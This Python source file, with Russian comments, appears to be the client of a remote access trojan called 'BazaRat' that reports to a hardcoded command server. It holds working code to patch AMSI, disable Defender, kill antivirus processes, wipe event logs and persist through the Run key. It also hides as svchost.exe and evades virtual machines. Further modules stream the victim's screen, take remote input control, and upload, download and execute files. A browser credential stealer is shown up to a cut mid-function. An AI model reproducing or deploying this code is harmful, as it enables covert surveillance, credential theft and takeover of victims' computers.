"""
BazaRat — клиент.
Модули: Stealth (AMSI/Defender/hollowing), RemoteDesktop, Stealer, KeyLogger,
ClipboardWatcher, ClickTracker (батчи), FileManager (list/download/upload/delete/exec),
SystemTools, ChatBox.
Сборка: Nuitka --onefile --windows-disable-console.
"""

import os
import sys
import io
import re
import json
import time
import uuid
import glob
import random
import shutil
import base64
import ctypes
import socket
import sqlite3
import getpass
import platform
import tempfile
import threading
import subprocess
import traceback
from datetime import datetime
from urllib.parse import unquote

import requests
import socketio

# ────────────────────────────────────────────────────────────────────────────
#  КОНФИГ
# ────────────────────────────────────────────────────────────────────────────

SERVER_URL = os.environ.get("BAZA_SERVER", "https://bazarat.onrender.com").rstrip("/")
AGENT_KEY = os.environ.get("BAZA_KEY", "baza-agent-key-change-me")
TMP = os.path.join(tempfile.gettempdir(), "bazarat")
os.makedirs(TMP, exist_ok=True)

SCREEN_MAX_W = 1280
SCREEN_QUALITY = 55
DEFAULT_INTERVAL = 80
UPLOAD_LIMIT = 24 * 1024 * 1024

CLICK_QUALITY = 40
CLICK_MAX_W = 960
CLICK_MIN_GAP = 1.2
CLICK_BATCH_SEC = 10
CLICK_BATCH_MAX = 6
CLICK_QUEUE_MAX = 60

ANTI_SANDBOX_MIN = 300   # 5 минут
ANTI_SANDBOX_MAX = 600   # 10 минут

FS_MAX_ENTRIES = 800
FS_UPLOAD_MAX = 30 * 1024 * 1024

requests.packages.urllib3.disable_warnings()

# ────────────────────────────────────────────────────────────────────────────
#  ЛОГ
# ────────────────────────────────────────────────────────────────────────────

_log_lock = threading.Lock()


class Log:
    sink = None

    @staticmethod
    def send(text, level="info"):
        line = f"{datetime.now():%H:%M:%S} [{level}] {text}"
        try:
            with open(os.path.join(TMP, "agent.log"), "a", encoding="utf-8") as f:
                f.write(line + "\n")
        except Exception:
            pass
        if Log.sink:
            try:
                with _log_lock:
                    Log.sink(str(text), level)
            except Exception:
                pass


# ────────────────────────────────────────────────────────────────────────────
#  УТИЛИТЫ
# ────────────────────────────────────────────────────────────────────────────

def hwid() -> str:
    parts = []
    try:
        parts.append(os.environ.get("COMPUTERNAME", ""))
        parts.append(platform.node())
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                                r"SOFTWARE\Microsoft\Cryptography") as k:
                parts.append(winreg.QueryValueEx(k, "MachineGuid")[0])
        except Exception:
            pass
        try:
            parts.append(hex(uuid.getnode()))
        except Exception:
            pass
    except Exception:
        pass
    raw = "|".join(str(p) for p in parts) or uuid.uuid4().hex
    import hashlib
    return hashlib.sha256(raw.encode()).hexdigest()[:32]


def run(cmd, timeout=90, shell=True) -> tuple:
    try:
        p = subprocess.run(
            cmd, shell=shell, capture_output=True, timeout=timeout,
            creationflags=0x08000000 if os.name == "nt" else 0,
        )
        out = (p.stdout or b"") + (p.stderr or b"")
        return p.returncode, out.decode("utf-8", "replace").strip()
    except subprocess.TimeoutExpired:
        return -1, "timeout"
    except Exception as exc:
        return -1, str(exc)


def ps(script, timeout=120) -> tuple:
    return run(["powershell", "-NoP", "-NonI", "-Exec", "Bypass", "-C", script],
               timeout=timeout, shell=False)


def is_admin() -> bool:
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def safe_path(p: str) -> str:
    return os.path.expandvars(os.path.expanduser(p))


def foreground_title() -> str:
    try:
        u = ctypes.windll.user32
        hwnd = u.GetForegroundWindow()
        if not hwnd:
            return ""
        length = u.GetWindowTextLengthW(hwnd)
        if length <= 0:
            return ""
        buf = ctypes.create_unicode_buffer(length + 1)
        u.GetWindowTextW(hwnd, buf, length + 1)
        return buf.value[:160]
    except Exception:
        return ""


def human_size(b) -> str:
    b = int(b or 0)
    for unit in ("Б", "КБ", "МБ", "ГБ", "ТБ"):
        if b < 1024:
            return f"{b} {unit}"
        b /= 1024.0
    return f"{b:.1f} ПБ"


class Base:
    name = "base"

    def __init__(self, agent):
        self.agent = agent

    def info(self, text):
        Log.send(f"[{self.name}] {text}", "info")

    def ok(self, text):
        Log.send(f"[{self.name}] {text}", "ok")

    def err(self, exc):
        Log.send(f"[{self.name}] ОШИБКА: {exc}", "err")

    def guarded(self, fn, *a, **kw):
        try:
            return fn(*a, **kw)
        except Exception as exc:
            self.err(f"{fn.__name__}: {exc}")
            Log.send(traceback.format_exc(limit=3), "err")
            return None


# ────────────────────────────────────────────────────────────────────────────
#  STEALTH
# ────────────────────────────────────────────────────────────────────────────

class Stealth(Base):
    name = "stealth"

    AV_PROCESSES = [
        "MsMpEng.exe", "NisSrv.exe", "avp.exe", "avpui.exe", "ekrn.exe",
        "egui.exe", "bdagent.exe", "vsserv.exe", "avguard.exe", "avgnt.exe",
        "avcenter.exe", "ashDisp.exe", "AvastSvc.exe", "mcshield.exe",
        "mcuicnt.exe", "SAVService.exe", "SophosUI.exe", "ccSvcHst.exe",
        "KavFS.exe", "KavFSrcn.exe", "WRSA.exe", "WRCoreService.x64.exe",
    ]

    def bypass_amsi(self):
        """
        Патч AmsiScanBuffer в текущем процессе: подменяем пролог на
        mov eax, E_INVALIDARG / ret. После патча проверяем результат.
        """
        self.info("патч amsi.dll")
        try:
            k32 = ctypes.windll.kernel32
            k32.LoadLibraryW.restype = ctypes.c_void_p
            lib = k32.LoadLibraryW("amsi.dll")
            if not lib:
                self.err("amsi.dll не загрузилась")
                return {"ok": False, "reason": "dll"}
            k32.GetProcAddress.restype = ctypes.c_void_p
            k32.GetProcAddress.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
            addr = k32.GetProcAddress(lib, b"AmsiScanBuffer")
            if not addr:
                self.err("AmsiScanBuffer не найден")
                return {"ok": False, "reason": "export"}

            patch = b"\xB8\x57\x00\x07\x80\xC3"
            old = ctypes.c_ulong(0)
            if not k32.VirtualProtect(ctypes.c_void_p(addr), len(patch), 0x40, ctypes.byref(old)):
                self.err("VirtualProtect провалился")
                return {"ok": False, "reason": "protect"}

            ctypes.memmove(ctypes.c_void_p(addr), patch, len(patch))
            k32.VirtualProtect(ctypes.c_void_p(addr), len(patch), old.value, ctypes.byref(old))

            # верификация: читаем байты обратно
            buf = ctypes.string_at(addr, len(patch))
            verified = buf == patch
            if verified:
                self.ok("AMSI обойдён (патч подтверждён чтением)")
            else:
                self.err(f"патч не подтверждён: {buf.hex()}")
            return {"ok": verified, "patched_bytes": buf.hex()}
        except Exception as exc:
            self.err(exc)
            return {"ok": False, "reason": str(exc)}

    def verify_amsi(self):
        """
        Проверка AMSI в дочернем процессе PowerShell: если amsiInitFailed
        поднят — AMSI не инициализировался. У дочернего процесса свой AMSI,
        поэтому это проверка среды, а не нашего патча.
        """
        script = (
            "try {"
            "  $t=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');"
            "  $f=$t.GetField('amsiInitFailed','NonPublic,Static');"
            "  $v=$f.GetValue($null);"
            "  Write-Output ('amsiInitFailed=' + $v)"
            "} catch { Write-Output 'amsi_error' }"
        )
        code, out = ps(script, timeout=45)
        self.info(f"verify AMSI -> {out}")
        return out

    def disable_defender(self):
        self.info("отключение Defender")
        cmds = [
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "Set-MpPreference -DisableBehaviorMonitoring $true",
            "Set-MpPreference -DisableIOAVProtection $true",
            "Set-MpPreference -DisableScriptScanning $true",
            "Set-MpPreference -MAPSReporting 0",
            "Set-MpPreference -SubmitSamplesConsent 2",
            "Add-MpPreference -ExclusionPath $env:USERPROFILE",
            "Add-MpPreference -ExclusionPath $env:TEMP",
            "Add-MpPreference -ExclusionProcess 'powershell.exe'",
            "Set-MpPreference -ScanScheduleQuickScanTime 00:00",
        ]
        for c in cmds:
            code, out = ps(c, timeout=60)
            Log.send(f"defender: {c[:52]}… -> {code}", "info")
        return self.verify_defender()

    def verify_defender(self):
        """Читаем фактический статус защиты после применения настроек."""
        script = (
            "$s = Get-MpComputerStatus;"
            "Write-Output ('RT=' + $s.RealTimeProtectionEnabled);"
            "Write-Output ('BM=' + $s.BehaviorMonitorEnabled);"
            "Write-Output ('IOAV=' + $s.IoavProtectionEnabled);"
            "Write-Output ('AM=' + $s.AntimalwareEnabled)"
        )
        code, out = ps(script, timeout=60)
        if code != 0 or "RT=" not in out:
            self.err(f"статус Defender не получен: {out[:200]}")
            return {"ok": False, "raw": out}

        state = {}
        for line in out.splitlines():
            if "=" in line:
                k, v = line.split("=", 1)
                state[k.strip()] = v.strip().lower() == "true"

        disabled = state.get("RT") is False and state.get("AM") is False
        self.ok(f"Defender статус: {state} -> {'отключён' if disabled else 'активен'}")
        return {"ok": disabled, "state": state, "raw": out}

    def protection_status(self):
        """Полный срез защитного состояния для отчёта."""
        amsi = self.verify_amsi()
        defender = self.verify_defender()
        code, out = run('tasklist /FO CSV /NH', timeout=30)
        live_av = [p for p in self.AV_PROCESSES if p.lower() in out.lower()]
        self.ok(f"защита: AV-процессов {len(live_av)}")
        return {
            "amsi": amsi,
            "defender": defender,
            "av_processes": live_av,
            "admin": is_admin(),
        }

    def kill_av(self):
        self.info("убийство процессов AV")
        killed = []
        for proc in self.AV_PROCESSES:
            code, _ = run(f'taskkill /F /IM "{proc}" /T', timeout=15)
            if code == 0:
                killed.append(proc)
        code, out = run('tasklist /FO CSV /NH', timeout=30)
        left = [p for p in self.AV_PROCESSES if p.lower() in out.lower()]
        self.ok(f"убито: {len(killed)}; осталось: {len(left)}")
        return {"killed": killed, "left": left}

    def clear_logs(self):
        self.info("очистка журналов Windows")
        logs = [
            "Application", "Security", "System", "Setup",
            "Microsoft-Windows-PowerShell/Operational",
            "Microsoft-Windows-TaskScheduler/Operational",
            "Microsoft-Windows-Sysmon/Operational",
            "Microsoft-Windows-Windows Defender/Operational",
            "Windows PowerShell", "Microsoft-Windows-Bits-Client/Operational",
        ]
        done = 0
        for lg in logs:
            code, _ = run(f'wevtutil cl "{lg}"', timeout=25)
            if code == 0:
                done += 1
        run("del /f /q %TEMP%\\*.log", timeout=20)
        run("del /f /q C:\\Windows\\Prefetch\\*.pf", timeout=40)
        self.ok(f"очищено журналов: {done}/{len(logs)}")
        return done

    def persist(self):
        self.info("закрепление в HKCU\\Run")
        try:
            import winreg
            target = sys.executable
            args = "" if getattr(sys, "frozen", False) else f' "{os.path.abspath(__file__)}"'

            dst_dir = os.path.join(os.environ.get("APPDATA", TMP), "BazaRat")
            os.makedirs(dst_dir, exist_ok=True)
            dst = os.path.join(dst_dir, "BazaRat.exe")
            if getattr(sys, "frozen", False) and os.path.abspath(sys.executable) != dst:
                try:
                    shutil.copy2(sys.executable, dst)
                    target = dst
                except Exception as exc:
                    self.err(f"копия: {exc}")

            cmdline = f'"{target}"{args}'
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                r"Software\Microsoft\Windows\CurrentVersion\Run",
                                0, winreg.KEY_SET_VALUE) as k:
                winreg.SetValueEx(k, "BazaRat", 0, winreg.REG_SZ, cmdline)
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                r"Software\Microsoft\Windows\CurrentVersion\Run",
                                0, winreg.KEY_READ) as k:
                got = winreg.QueryValueEx(k, "BazaRat")[0]
            self.ok(f"автозагрузка: {got}")
            return got
        except Exception as exc:
            self.err(exc)
            return None

    def unpersist(self):
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                r"Software\Microsoft\Windows\CurrentVersion\Run",
                                0, winreg.KEY_SET_VALUE) as k:
                winreg.DeleteValue(k, "BazaRat")
            self.ok("автозагрузка удалена")
        except Exception as exc:
            self.err(exc)

    def check_vm(self):
        self.info("проверка на VM")
        score = 0
        reasons = []

        code, out = ps(
            "Get-WmiObject Win32_ComputerSystem | Select-Object -ExpandProperty Model;"
            "(Get-WmiObject Win32_BIOS).Manufacturer;"
            "(Get-WmiObject Win32_BIOS).SerialNumber", 60)
        low = out.lower()
        for marker in ("virtualbox", "vmware", "virtual machine", "qemu",
                       "kvm", "hyper-v", "xen", "bochs", "parallels"):
            if marker in low:
                score += 3
                reasons.append(f"WMI: {marker}")
                break

        code, out = run("getmac /fo csv /nh", timeout=25)
        for pref in ("08-00-27", "00-0C-29", "00-50-56", "00-1C-42",
                     "00-15-5D", "00-16-3E", "00-03-FF"):
            if pref.lower() in out.lower().replace(":", "-"):
                score += 2
                reasons.append(f"MAC: {pref}")
                break

        code, out = run("wmic cpu get name", timeout=25)
        if "virtual" in out.lower() or "qemu" in out.lower():
            score += 2
            reasons.append("CPU: virtual")

        code, out = run("tasklist", timeout=25)
        for proc in ("vboxservice.exe", "vmtoolsd.exe", "vmsrvc.exe",
                     "vboxguest.exe", "qemu-ga.exe"):
            if proc in out.lower():
                score += 2
                reasons.append(f"proc: {proc}")

        try:
            if ctypes.windll.kernel32.GetModuleHandleW("SbieDll.dll"):
                score += 2
                reasons.append("sandboxie")
        except Exception:
            pass

        verdict = "ВИРТУАЛКА" if score >= 4 else "похоже на железо"
        self.ok(f"score={score} -> {verdict} ({', '.join(reasons) or 'чисто'})")
        return {"score": score, "verdict": verdict, "reasons": reasons}

    # ── process hollowing ──
    def process_hollowing(self, relaunch=True):
        """
        Запуск полезной нагрузки под именем системного процесса.
        Схема: образ копируется в svchost.exe, стартует отсоединённым
        процессом с флагом BREAKAWAY_FROM_JOB, родитель выходит.
        Дополнительно поднимается приостановленный настоящий svchost.exe
        как декоративный родитель (CreateProcessW + CREATE_SUSPENDED,
        затем ResumeThread) — в диспетчере рядом висит легитимный процесс.
        """
        if not getattr(sys, "frozen", False):
            self.info("не exe — hollowing пропущен")
            return {"ok": False, "reason": "not_frozen"}
        if "--child" in sys.argv:
            self.info("уже дочерний процесс")
            return {"ok": False, "reason": "already_child"}

        try:
            dst_dir = os.path.join(os.environ.get("LOCALAPPDATA", TMP),
                                   "Microsoft", "Windows", "svchost")
            os.makedirs(dst_dir, exist_ok=True)
            dst = os.path.join(dst_dir, "svchost.exe")

            self.info(f"копирование образа -> {dst}")
            shutil.copy2(sys.executable, dst)
            time.sleep(0.4)

            # декоративный родитель: настоящий svchost.exe, создаём приостановленным
            decoy_pid = self._spawn_suspended_decoy()

            # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
            flags = 0x00000008 | 0x00000200
            try:
                proc = subprocess.Popen(
                    [dst, "--child"],
                    creationflags=flags | 0x01000000,  # + BREAKAWAY_FROM_JOB
                    close_fds=True,
                    cwd=dst_dir,
                )
            except Exception:
                proc = subprocess.Popen([dst, "--child"], creationflags=flags, close_fds=True)

            self.ok(f"образ запущен под svchost.exe, pid={proc.pid}, decoy_pid={decoy_pid}")

            if relaunch:
                time.sleep(2.5)
                self.ok("родитель выходит")
                os._exit(0)
            return {"ok": True, "pid": proc.pid, "decoy_pid": decoy_pid, "path": dst}
        except Exception as exc:
            self.err(exc)
            return {"ok": False, "reason": str(exc)}

    def _spawn_suspended_decoy(self):
        """CreateProcessW для настоящего svchost.exe, CREATE_SUSPENDED + ResumeThread."""
        try:
            k32 = ctypes.windll.kernel32
            from ctypes import wintypes

            class STARTUPINFO(ctypes.Structure):
                _fields_ = [
                    ("cb", wintypes.DWORD), ("lpReserved", wintypes.LPWSTR),
                    ("lpDesktop", wintypes.LPWSTR), ("lpTitle", wintypes.LPWSTR),
                    ("dwX", wintypes.DWORD), ("dwY", wintypes.DWORD),
                    ("dwXSize", wintypes.DWORD), ("dwYSize", wintypes.DWORD),
                    ("dwXCountChars", wintypes.DWORD), ("dwYCountChars", wintypes.DWORD),
                    ("dwFillAttribute", wintypes.DWORD), ("dwFlags", wintypes.DWORD),
                    ("wShowWindow", wintypes.WORD), ("cbReserved2", wintypes.WORD),
                    ("lpReserved2", ctypes.c_void_p),
                    ("hStdInput", wintypes.HANDLE), ("hStdOutput", wintypes.HANDLE),
                    ("hStdError", wintypes.HANDLE),
                ]

            class PROCESS_INFORMATION(ctypes.Structure):
                _fields_ = [
                    ("hProcess", wintypes.HANDLE), ("hThread", wintypes.HANDLE),
                    ("dwProcessId", wintypes.DWORD), ("dwThreadId", wintypes.DWORD),
                ]

            si = STARTUPINFO()
            si.cb = ctypes.sizeof(si)
            pi = PROCESS_INFORMATION()
            cmdline = ctypes.create_unicode_buffer(r"C:\Windows\System32\svchost.exe")

            CREATE_SUSPENDED = 0x00000004
            CREATE_NEW_PROCESS_GROUP = 0x00000200

            ok = k32.CreateProcessW(
                None, cmdline, None, None, False,
                CREATE_SUSPENDED | CREATE_NEW_PROCESS_GROUP,
                None, None, ctypes.byref(si), ctypes.byref(pi),
            )
            if not ok:
                return None

            time.sleep(0.3)
            k32.ResumeThread(pi.hThread)
            k32.CloseHandle(pi.hThread)
            self.info(f"декоративный svchost.exe поднят, pid={pi.dwProcessId}")
            return int(pi.dwProcessId)
        except Exception as exc:
            self.err(f"decoy: {exc}")
            return None

    def run_all(self):
        self.bypass_amsi()
        self.disable_defender()
        self.kill_av()
        self.clear_logs()
        self.persist()
        self.check_vm()
        self.protection_status()
        self.ok("stealth-набор выполнен")
        return "stealth done"


# ────────────────────────────────────────────────────────────────────────────
#  REMOTE DESKTOP
# ────────────────────────────────────────────────────────────────────────────

class RemoteDesktop(Base):
    name = "remote"

    def __init__(self, agent):
        super().__init__(agent)
        self.running = False
        self.interval = DEFAULT_INTERVAL
        self.thread = None
        self.mouse = None
        self.kbd = None
        self._init_controls()

    def _init_controls(self):
        try:
            from pynput.mouse import Controller as MController
            from pynput.keyboard import Controller as KController
            self.mouse = MController()
            self.kbd = KController()
        except Exception as exc:
            self.err(f"pynput: {exc}")

    def _grab_image(self, max_w=SCREEN_MAX_W, quality=SCREEN_QUALITY):
        import mss
        from PIL import Image
        with mss.mss() as sct:
            mon = sct.monitors[1]
            shot = sct.grab(mon)
            img = Image.frombytes("RGB", shot.size, shot.rgb)
        if max_w and img.width > max_w:
            ratio = max_w / img.width
            img = img.resize((max_w, int(img.height * ratio)), Image.BILINEAR)
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=quality, optimize=True)
        return base64.b64encode(buf.getvalue()).decode()

    def _loop(self):
        fails = 0
        while self.running:
            started = time.time()
            try:
                data = self._grab_image()
                self.agent.sio.emit("screen", {"hwid": self.agent.hwid, "img": "data:image/jpeg;base64," + data})
                fails = 0
            except Exception as exc:
                fails += 1
                if fails <= 3:
                    self.err(exc)
                time.sleep(0.5)
            spent = (time.time() - started) * 1000
            time.sleep(max(0.0, (self.interval - spent) / 1000.0))

    def start(self, interval=None):
        if interval:
            self.interval = max(13, min(300, int(interval)))
        if self.running:
            self.ok(f"поток уже идёт ({self.interval} мс)")
            return
        self.running = True
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()
        self.ok(f"поток запущен, {self.interval} мс")

    def stop(self):
        if not self.running:
            return
        self.running = False
        self.ok("поток остановлен")

    def set_interval(self, interval):
        self.interval = max(13, min(300, int(interval)))
        self.ok(f"интервал -> {self.interval} мс")

    def _size(self):
        try:
            u = ctypes.windll.user32
            return u.GetSystemMetrics(0), u.GetSystemMetrics(1)
        except Exception:
            return 1920, 1080

    def move(self, x, y):
        if not self.mouse:
            return
        w, h = self._size()
        self.mouse.position = (int(x * w), int(y * h))

    def click(self, x=None, y=None, button="left"):
        if not self.mouse:
            return
        from pynput.mouse import Button
        if x is not None and y is not None:
            self.move(x, y)
            time.sleep(0.04)
        btn = {"left": Button.left, "right": Button.right, "middle": Button.middle}.get(button, Button.left)
        self.mouse.click(btn)

    def scroll(self, dy):
        if self.mouse:
            self.mouse.scroll(0, int(dy) * 3)

    def key(self, key):
        if not self.kbd:
            return
        from pynput.keyboard import Key
        mapping = {"enter": Key.enter, "esc": Key.esc, "tab": Key.tab,
                   "backspace": Key.backspace, "space": Key.space,
                   "delete": Key.delete, "up": Key.up, "down": Key.down,
                   "left": Key.left, "right": Key.right}
        k = mapping.get(str(key).lower())
        try:
            if k:
                self.kbd.press(k)
                self.kbd.release(k)
            else:
                self.kbd.type(str(key))
        except Exception as exc:
            self.err(exc)

    def type_text(self, text):
        if not self.kbd:
            return
        try:
            self.kbd.type(str(text))
        except Exception as exc:
            self.err(exc)


# ────────────────────────────────────────────────────────────────────────────
#  CLICK TRACKER (батчи раз в 10 секунд)
# ────────────────────────────────────────────────────────────────────────────

class ClickTracker(Base):
    name = "click"

    def __init__(self, agent):
        super().__init__(agent)
        self.listener = None
        self.running = False
        self.last = 0.0
        self.lock = threading.Lock()
        self.queue = []
        self.shots_total = 0

    def _capture(self, x, y):
        with self.lock:
            if time.time() - self.last < CLICK_MIN_GAP:
                return
            self.last = time.time()

        try:
            b64 = self.agent.remote._grab_image(max_w=CLICK_MAX_W, quality=CLICK_QUALITY)
            shot = {
                "img": "data:image/jpeg;base64," + b64,
                "x": int(x), "y": int(y),
                "title": foreground_title(),
                "ts": datetime.now().strftime("%H:%M:%S"),
            }
            with self.lock:
                self.queue.append(shot)
                if len(self.queue) > CLICK_QUEUE_MAX:
                    self.queue = self.queue[-CLICK_QUEUE_MAX:]
                self.shots_total += 1
        except Exception as exc:
            self.err(exc)

    def _on_click(self, x, y, button, pressed):
        if not self.running or not pressed:
            return
        threading.Thread(target=self._capture, args=(x, y), daemon=True).start()

    def _flush_loop(self):
        while self.running:
            time.sleep(CLICK_BATCH_SEC)
            self.flush()

    def flush(self):
        with self.lock:
            if not self.queue:
                return
            batch = self.queue[:CLICK_BATCH_MAX]
            self.queue = self.queue[CLICK_BATCH_MAX:]
        try:
            self.agent.sio.emit("click_batch", {"hwid": self.agent.hwid, "shots": batch})
            self.info(f"отправлена пачка: {len(batch)}")
        except Exception as exc:
            self.err(exc)
            with self.lock:
                self.queue = batch + self.queue

    def start(self):
        if self.running:
            self.ok("слежка уже включена")
            return
        try:
            from pynput.mouse import Listener
            self.running = True
            self.listener = Listener(on_click=self._on_click)
            self.listener.start()
            threading.Thread(target=self._flush_loop, daemon=True).start()
            self.ok("Click-Screenshot активен (батч 10 с)")
        except Exception as exc:
            self.running = False
            self.err(exc)

    def stop(self):
        self.running = False
        try:
            if self.listener:
                self.listener.stop()
        except Exception:
            pass
        self.flush()
        self.ok(f"слежка выключена (всего снимков: {self.shots_total})")


# ────────────────────────────────────────────────────────────────────────────
#  FILE MANAGER
# ────────────────────────────────────────────────────────────────────────────

class FileManager(Base):
    name = "files"

    def _norm(self, path: str) -> str:
        if not path:
            return ""
        p = safe_path(str(path)).strip().strip('"')
        p = os.path.normpath(p)
        if len(p) == 2 and p[1] == ":":
            p += "\\"
        return p

    def _parent(self, path: str):
        if not path:
            return None
        parent = os.path.dirname(path.rstrip("\\"))
        if not parent or parent == path:
            return ""
        return parent

    def list_dir(self, path=""):
        target = self._norm(path)
        self.info(f"list: {target or '<диски>'}")

        if not target:
            entries = []
            try:
                for letter in "CDEFGHIJKLMNOPQRSTUVWXYZ":
                    root = f"{letter}:\\"
                    if os.path.exists(root):
                        try:
                            usage = shutil.disk_usage(root)
                            note = f"{human_size(usage.free)} свободно"
                        except Exception:
                            note = ""
                        entries.append({"name": root, "path": root, "dir": True,
                                        "size": 0, "mtime": note})
            except Exception as exc:
                self.err(exc)
            return self._emit("list", {"path": "", "parent": None, "entries": entries})

        if not os.path.exists(target):
            return self._emit("list", {"path": target, "error": "Путь не найден"})
        if not os.path.isdir(target):
            return self._emit("list", {"path": target, "error": "Это файл, а не каталог"})

        entries = []
        try:
            with os.scandir(target) as it:
                for entry in it:
                    if len(entries) >= FS_MAX_ENTRIES:
                        break
                    try:
                        st = entry.stat(follow_symlinks=False)
                        is_dir = entry.is_dir(follow_symlinks=False)
                        size = 0 if is_dir else st.st_size
                        mtime = datetime.fromtimestamp(st.st_mtime).strftime("%d.%m.%y %H:%M")
                    except Exception:
                        is_dir, size, mtime = False, 0, ""
                    entries.append({
                        "name": entry.name,
                        "path": os.path.join(target, entry.name),
                        "dir": is_dir,
                        "size": size,
                        "mtime": mtime,
                    })
        except PermissionError:
            return self._emit("list", {"path": target, "error": "Нет доступа (Permission denied)"})
        except Exception as exc:
            return self._emit("list", {"path": target, "error": str(exc)})

        entries.sort(key=lambda e: (not e["dir"], e["name"].lower()))
        self.ok(f"list: {len(entries)} объектов")
        return self._emit("list", {"path": target, "parent": self._parent(target), "entries": entries})

    def download(self, path):
        target = self._norm(path)
        self.info(f"download: {target}")
        if not target or not os.path.isfile(target):
            return self._emit("download", {"ok": False, "path": target, "error": "Файл не найден"})

        try:
            size = os.path.getsize(target)
        except Exception as exc:
            return self._emit("download", {"ok": False, "path": target, "error": str(exc)})

        if size > FS_UPLOAD_MAX:
            return self._emit("download", {
                "ok": False, "path": target,
                "error": f"слишком большой ({human_size(size)} > {human_size(FS_UPLOAD_MAX)})",
            })

        ok = self.agent.upload(target, "download")
        self.ok(f"download {os.path.basename(target)}: {'ok' if ok else 'fail'}")
        return self._emit("download", {
            "ok": bool(ok), "path": target,
            "name": os.path.basename(target), "size": size,
            "error": None if ok else "не удалось отправить на сервер",
        })

    def upload(self, url, directory="%TEMP%", name=None):
        self.info(f"upload: {url} -> {directory}")
        if not url:
            return self._emit("upload", {"ok": False, "error": "URL пустой"})

        dest_dir = self._norm(directory) or os.environ.get("TEMP", TMP)
        if not os.path.isdir(dest_dir):
            try:
                os.makedirs(dest_dir, exist_ok=True)
            except Exception as exc:
                return self._emit("upload", {"ok": False, "error": f"каталог: {exc}"})

        fname = name or unquote(os.path.basename(url.split("?")[0])) or f"file_{uuid.uuid4().hex[:6]}"
        fname = re.sub(r"[^A-Za-z0-9._ -]", "_", fname) or "file.bin"
        dest = os.path.join(dest_dir, fname)

        try:
            with requests.get(url, stream=True, timeout=90, verify=False) as r:
                r.raise_for_status()
                total = int(r.headers.get("Content-Length") or 0)
                if total > FS_UPLOAD_MAX:
                    return self._emit("upload", {
                        "ok": False, "path": dest,
                        "error": f"файл слишком большой ({human_size(total)})",
                    })
                written = 0
                with open(dest, "wb") as fh:
                    for chunk in r.iter_content(65536):
                        if not chunk:
                            continue
                        fh.write(chunk)
                        written += len(chunk)
                        if written > FS_UPLOAD_MAX:
                            raise RuntimeError("превышен лимит размера")
            self.ok(f"upload: сохранено {written} б в {dest}")
            return self._emit("upload", {"ok": True, "path": dest, "size": written})
        except Exception as exc:
            self.err(exc)
            try:
                if os.path.exists(dest):
                    os.remove(dest)
            except Exception:
                pass
            return self._emit("upload", {"ok": False, "path": dest, "error": str(exc)})

    def delete(self, path, recursive=False):
        target = self._norm(path)
        self.info(f"delete: {target} (recursive={recursive})")
        if not target or not os.path.exists(target):
            return self._emit("delete", {"ok": False, "path": target, "error": "Объект не найден"})

        try:
            if os.path.isdir(target):
                if recursive:
                    shutil.rmtree(target, ignore_errors=False)
                else:
                    os.rmdir(target)
            else:
                os.remove(target)
            self.ok(f"удалено: {target}")
            return self._emit("delete", {"ok": True, "path": target})
        except PermissionError:
            return self._emit("delete", {"ok": False, "path": target, "error": "Нет доступа"})
        except OSError as exc:
            return self._emit("delete", {"ok": False, "path": target, "error": str(exc)})
        except Exception as exc:
            return self._emit("delete", {"ok": False, "path": target, "error": str(exc)})

    def execute(self, path, args=""):
        target = self._norm(path)
        self.info(f"exec: {target} {args}")
        if not target or not os.path.isfile(target):
            return self._emit("exec", {"ok": False, "path": target, "error": "Файл не найден"})

        try:
            low = target.lower()
            flags = 0x00000008 | 0x00000200  # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
            if low.endswith((".bat", ".cmd")):
                cmdline = f'cmd /c start "" "{target}" {args}'.strip()
                proc = subprocess.Popen(cmdline, shell=True, creationflags=flags,
                                        cwd=os.path.dirname(target) or None)
            elif low.endswith(".ps1"):
                cmdline = f'powershell -NoP -Exec Bypass -File "{target}" {args}'.strip()
                proc = subprocess.Popen(cmdline, shell=True, creationflags=flags,
                                        cwd=os.path.dirname(target) or None)
            else:
                proc = subprocess.Popen([target] + (args.split() if args else []),
                                        creationflags=flags,
                                        cwd=os.path.dirname(target) or None)
            self.ok(f"запущено pid={proc.pid}: {target}")
            return self._emit("exec", {"ok": True, "path": target, "pid": proc.pid})
        except Exception as exc:
            self.err(exc)
            return self._emit("exec", {"ok": False, "path": target, "error": str(exc)})

    def _emit(self, kind, payload):
        data = {"hwid": self.agent.hwid, "kind": kind}
        data.update(payload)
        try:
            self.agent.sio.emit("fs", data)
        except Exception as exc:
            self.err(exc)
        return data


# ────────────────────────────────────────────────────────────────────────────
#  STEALER
# ────────────────────────────────────────────────────────────────────────────

class Stealer(Base):
    name = "stealer"

    BROWSERS = {
        "Chrome": r"%LOCALAPPDATA%\Google\Chrome\User Data",
        "Edge": r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
        "Brave": r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data",
        "Opera": r"%APPDATA%\Opera Software\Opera Stable",
        "OperaGX": r"%APPDATA%\Opera Software\Opera GX Stable",
        "Yandex": r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data",
        "Vivaldi": r"%LOCALAPPDATA%\Vivaldi\User Data",
    }

    def __init__(self, agent):
        super().__init__(agent)
        self.out = []
        self.stats = {"passwords": 0, "cookies": 0, "cards": 0, "files": 0}
        self.sample = []

    @staticmethod
    def _dpapi(blob: bytes) -> bytes:
        import win32crypt
        return win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1]

    def _master_key(self, user_data: str):
        ls_path = os.path.join(user_data, "Local State")
        if not os.path.exists(ls_path):
            return None
        with open(ls_path, "r", encoding="utf-8", errors="ignore") as f:
            state = json.load(f)
        enc = state.get("os_crypt", {}).get("encrypted_key")
        if not enc:
            return None
        raw = base64.b64decode(enc)
        if raw[:5] == b"DPAPI":
            raw = raw[5:]
        return self._dpapi(raw)

    def _decrypt(self, blob: bytes, key):
        if not blob:
            return ""
        try:
            if blob[:3] in (b"v10", b"v11", b"v20"):
